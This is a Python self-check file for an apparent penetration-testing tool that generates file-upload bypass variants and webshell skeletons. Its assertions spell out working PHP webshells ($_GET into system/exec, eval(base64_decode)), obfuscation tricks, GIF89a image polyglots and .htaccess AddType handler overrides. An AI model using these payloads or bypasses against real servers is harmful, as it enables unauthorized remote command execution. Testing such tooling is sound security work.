"""Headless verification of the bundled registry and core acceptance paths.

Run with ``upload-tui --check`` (or ``python -m upload_tui --check``).  It
never launches the GUI, writes a file, opens a network connection or executes
generated text; it only builds strings in memory.
"""

from __future__ import annotations

from dataclasses import dataclass

from .model import UploadPayload
from .pipeline import run_pipeline
from .recommender import conflict_warnings, recommend
from ..htaccess import HtaccessSpec
from ..webshell.spec import WebshellSpec


@dataclass
class CheckResult:
    name: str
    passed: bool
    detail: str = ""


def _pipe(registry, ids: list[str], **payload_kwargs):
    transforms = [registry.transforms[item] for item in ids]
    return run_pipeline(UploadPayload(**payload_kwargs), transforms)


def run_self_check(registry) -> list[CheckResult]:
    results: list[CheckResult] = []

    def check(name: str, condition: bool, detail: str = "") -> None:
        results.append(CheckResult(name=name, passed=bool(condition), detail=detail))

    check(
        "技术数量 >= 55 且每个类别有技术",
        len(registry.transforms) >= 55 and len(registry.transform_categories()) >= 8,
        f"{len(registry.transforms)} 项 / {len(registry.transform_categories())} 类",
    )
    check(
        "过滤器假设 >= 20",
        len(registry.assumptions) >= 20,
        f"{len(registry.assumptions)} 项",
    )
    check(
        "组合策略 >= 12",
        len(registry.strategies) >= 12,
        f"{len(registry.strategies)} 项",
    )
    check(
        "请求/载荷模板 >= 60",
        len(registry.templates) >= 60,
        f"{len(registry.templates)} 项",
    )
    check(
        "解析差异速查 >= 8 个场景",
        len(registry.parser_notes) >= 8 and len(registry.notes_for([], "php")) >= 8,
        f"{len(registry.notes_for([], 'php'))} 项",
    )
    required_note_ids = {
        "apache_multi_extension",
        "nginx_fastcgi_split_path_info",
        "iis_semicolon_truncation",
        "php_cgi_fix_pathinfo",
        "php_fpm_security_limit_extensions",
        "image_rerender",
        "content_sniffing_nosniff",
        "tomcat_jspx",
    }
    check(
        "解析差异包含验收要求的 8 个场景",
        required_note_ids <= {note.id for note in registry.notes_for([], "php")},
    )

    case_result = _pipe(registry, ["ext_case_mix"])
    check(
        "大小写混合：shell.php → shell.PHP",
        case_result.variant.filename == "shell.PHP",
        case_result.variant.filename,
    )
    double_result = _pipe(registry, ["ext_case_mix", "ext_double_append_image"])
    check(
        "大小写 + 双扩展名顺序正确",
        double_result.variant.filename == "shell.PHP.jpg"
        and double_result.variant.transform_chain
        == ["ext_case_mix", "ext_double_append_image"],
        double_result.variant.filename,
    )

    config_result = _pipe(registry, ["config_htaccess_addtype"])
    check(
        "Apache .htaccess AddType 骨架",
        "AddType application/x-httpd-php .jpg" in config_result.variant.content_template
        and "filename=\".htaccess\"" in config_result.variant.request_skeleton,
    )

    apache_strategy = registry.strategies.get("apache_htaccess")
    if apache_strategy is not None:
        apache_result = _pipe(registry, apache_strategy.chain)
        skeleton = apache_result.variant.request_skeleton
        check(
            "策略 Apache .htaccess 生成 .htaccess + shell.jpg 两阶段",
            "filename=\".htaccess\"" in skeleton
            and "filename=\"shell.jpg\"" in skeleton
            and "AddType application/x-httpd-php .jpg" in skeleton,
        )
    else:
        check("策略 Apache .htaccess 存在", False)

    image_strategy = registry.strategies.get("image_whitelist_magic")
    if image_strategy is not None:
        image_result = _pipe(registry, image_strategy.chain)
        check(
            "策略 图片白名单 + 魔术字节 生成 multipart 骨架",
            image_result.variant.filename == "shell.php.jpg"
            and image_result.variant.content_type == "image/jpeg"
            and "multipart/form-data" in image_result.variant.request_skeleton
            and "GIF89a{PAYLOAD}" in image_result.variant.request_skeleton,
        )
    else:
        check("策略 图片白名单 + 魔术字节 存在", False)

    ext_rec = recommend(registry, ["ext_blacklist_php"], "php", [])
    rec_ids = [item.transform.id for item in ext_rec.items]
    wanted_ext = {
        "ext_alt_phtml",
        "ext_case_mix",
        "ext_double_append_image",
        "ext_ntfs_ads",
        "ext_semicolon",
    }
    check("扩展名黑名单推荐覆盖验收技术", wanted_ext <= set(rec_ids[:16]))

    ct_rec = recommend(registry, ["content_type_only"], "php", [])
    check(
        "仅校验 Content-Type 时推荐 Content-Type 变体",
        any(item.transform.id.startswith("ct_") for item in ct_rec.items[:4]),
    )

    both = recommend(registry, ["content_type_only", "ext_blacklist_php"], "php", [])
    check("扩展名黑名单 + 仅 Content-Type 假设冲突警告", bool(both.warnings))

    rerender = recommend(registry, ["image_rerender"], "php", [])
    top_ids = {item.transform.id for item in rerender.items[:12]}
    check(
        "二次渲染推荐包含 SVG / 非图片扩展 / .htaccess",
        {"polyglot_svg_script", "ext_alt_phtml", "config_htaccess_addtype"} <= top_ids,
    )
    applied_conflicts = conflict_warnings(registry, ["image_rerender"], ["magic_gif_prefix"])
    check(
        "二次渲染与 GIF 魔术字节冲突提示",
        any("二次渲染会移除魔术字节" in warning.message for warning in applied_conflicts),
    )

    apache_notes = registry.notes_for(["apache_only"], "apache")
    check(
        "apache_only 时显示 Apache 多扩展名说明",
        {"apache_multi_extension", "apache_mod_mime", "apache_allowoverride"}
        <= {note.id for note in apache_notes},
    )
    iis_notes = registry.notes_for(["iis_only"], "iis")
    check(
        "iis_only 时显示分号截断与 ::$DATA 说明",
        {"iis_semicolon_truncation", "iis_ntfs_data_stream"}
        <= {note.id for note in iis_notes},
    )

    addtype_template = registry.templates.get("cfg_tpl_htaccess_addtype")
    multipart_template = registry.templates.get("req_multipart_standard")
    race_template = registry.templates.get("race_tpl_full_sequence")
    check(
        ".htaccess 模板保留 {EXT} 占位符",
        addtype_template is not None and "{EXT}" in addtype_template.template,
    )
    check(
        "multipart 模板保留关键占位符",
        multipart_template is not None
        and all(
            token in multipart_template.template
            for token in ("{PAYLOAD}", "{FILENAME}", "{CONTENT_TYPE}", "{BOUNDARY}")
        ),
    )
    check(
        "竞争条件模板只给操作序列并保留风险提示",
        race_template is not None
        and "不自动执行" in race_template.template
        and "竞争条件需人工在授权环境中验证" in race_template.risk_note,
    )

    removed = _pipe(
        registry,
        ["ext_case_mix", "ext_double_append_image", "ct_image_jpeg"],
    ).without_step(1)
    check(
        "移除中间步骤后从基础输入重算后续",
        removed.variant.filename == "shell.PHP"
        and removed.variant.transform_chain == ["ext_case_mix", "ct_image_jpeg"],
        removed.variant.filename,
    )

    webshell = registry.webshell
    basic = webshell.generate(
        WebshellSpec(
            language="php",
            param_name="cmd",
            param_source="GET",
            func_name="system",
            var_name="x",
            param_encoding="none",
        )
    )
    check(
        "马骨架基础（验收 21）",
        basic.skeleton == "<?php $x=$_GET['cmd']; system($x); ?>",
        basic.skeleton,
    )
    custom = webshell.generate(
        WebshellSpec(
            language="php",
            param_name="a",
            var_name="y",
            func_name="exec",
            param_source="GET",
        )
    )
    check(
        "马骨架参数自定义（验收 22）",
        custom.skeleton == "<?php $y=$_GET['a']; exec($y); ?>",
        custom.skeleton,
    )
    source_checks = {
        "POST": "$_POST['a']",
        "COOKIE": "$_COOKIE['a']",
        "HEADER": "$_SERVER['HTTP_A']",
        "RAW_BODY": "file_get_contents('php://input')",
    }
    for source, expected in source_checks.items():
        skeleton = webshell.generate(
            WebshellSpec(
                language="php",
                param_name="a",
                var_name="y",
                func_name="exec",
                param_source=source,
            )
        ).skeleton
        check(f"参数来源 {source}", expected in skeleton, skeleton)
    for encoding, expected in {
        "base64": "base64_decode($_GET['a'])",
        "hex": "hex2bin($_GET['a'])",
        "gzinflate": "gzinflate(base64_decode($_GET['a']))",
    }.items():
        skeleton = webshell.generate(
            WebshellSpec(
                language="php",
                param_name="a",
                var_name="y",
                func_name="exec",
                param_encoding=encoding,
            )
        ).skeleton
        check(f"参数编码 {encoding}", expected in skeleton, skeleton)
    output_skeleton = webshell.generate(
        WebshellSpec(
            language="php",
            param_name="a",
            var_name="y",
            func_name="exec",
            output_encoding="base64",
        )
    ).skeleton
    check("输出编码 base64", "base64_encode(" in output_skeleton, output_skeleton)
    for op, expected in {
        "func_variable": "$f='exec'; $f($y);",
        "string_split": "'ex'.'ec'",
        "char_concat": "chr(101).chr(120).chr(101).chr(99)",
    }.items():
        skeleton = webshell.generate(
            WebshellSpec(
                language="php",
                param_name="a",
                var_name="y",
                func_name="exec",
                obfuscation=[op],
            )
        ).skeleton
        check(f"混淆选项 {op}", expected in skeleton, skeleton)
    base64_eval = webshell.generate(
        WebshellSpec(
            language="php",
            param_name="a",
            var_name="y",
            func_name="exec",
            obfuscation=["base64_eval"],
        )
    ).skeleton
    check(
        "base64_eval 骨架且 __B64_CODE__ 保留",
        base64_eval == "<?php eval(base64_decode('__B64_CODE__')); ?>",
        base64_eval,
    )
    image_skeleton = webshell.generate(
        WebshellSpec(
            language="php",
            param_name="a",
            var_name="y",
            func_name="exec",
            image_enabled=True,
            image_prefix=b"GIF89a",
            image_embed_mode="end",
        )
    )
    check(
        "图片马合成 end：GIF89a + {IMAGE_BYTES} + 代码骨架",
        image_skeleton.skeleton == "GIF89a{IMAGE_BYTES}<?php $y=$_GET['a']; exec($y); ?>"
        and "{IMAGE_BYTES}" in image_skeleton.skeleton,
        image_skeleton.skeleton,
    )
    check(
        "图片马风险提示要求真实图片替换",
        "需用真实图片替换 {IMAGE_BYTES} 后拼接" in image_skeleton.risk_note,
        image_skeleton.risk_note,
    )
    for language in ("jsp", "asp", "aspx", "perl", "python"):
        result = webshell.generate(WebshellSpec(language=language))
        check(
            f"语言切换 {language} 生成骨架并保留占位符",
            bool(result.skeleton) and "__VAR__" in result.skeleton,
        )
    unfilled = webshell.generate(
        WebshellSpec(language="php", param_name="", var_name="", func_name="")
    ).skeleton
    check(
        "未填参数时占位符保持原样",
        all(token in unfilled for token in ("__PARAM__", "__VAR__", "__FUNC__")),
        unfilled,
    )

    htaccess = registry.htaccess.generate()
    check(
        "htaccess 默认 AddType 骨架",
        htaccess.filename == ".htaccess"
        and "AddType application/x-httpd-php .jpg" in htaccess.content,
        htaccess.content,
    )
    htaccess_combo = registry.htaccess.generate(
        HtaccessSpec(
            extension="jpg, png",
            handler="",
            add_handler=True,
            set_handler=True,
            auto_prepend=True,
            target_path="",
            use_ifmodule=True,
            header_comment=False,
        )
    )
    check(
        "htaccess 组合骨架与占位符",
        htaccess_combo.content.startswith("<IfModule mod_mime.c>")
        and "AddHandler {HANDLER} .jpg .png" in htaccess_combo.content
        and '<FilesMatch "\\.(jpg|png)$">' in htaccess_combo.content
        and "php_value auto_prepend_file {TARGET_PATH}" in htaccess_combo.content,
        htaccess_combo.content,
    )
    htaccess_empty = registry.htaccess.generate(
        HtaccessSpec(add_type=False, header_comment=False)
    )
    check(
        "htaccess 未选指令时不伪造内容",
        htaccess_empty.content == "" and "未选择任何指令" in htaccess_empty.risk_note,
        htaccess_empty.risk_note,
    )

    return results
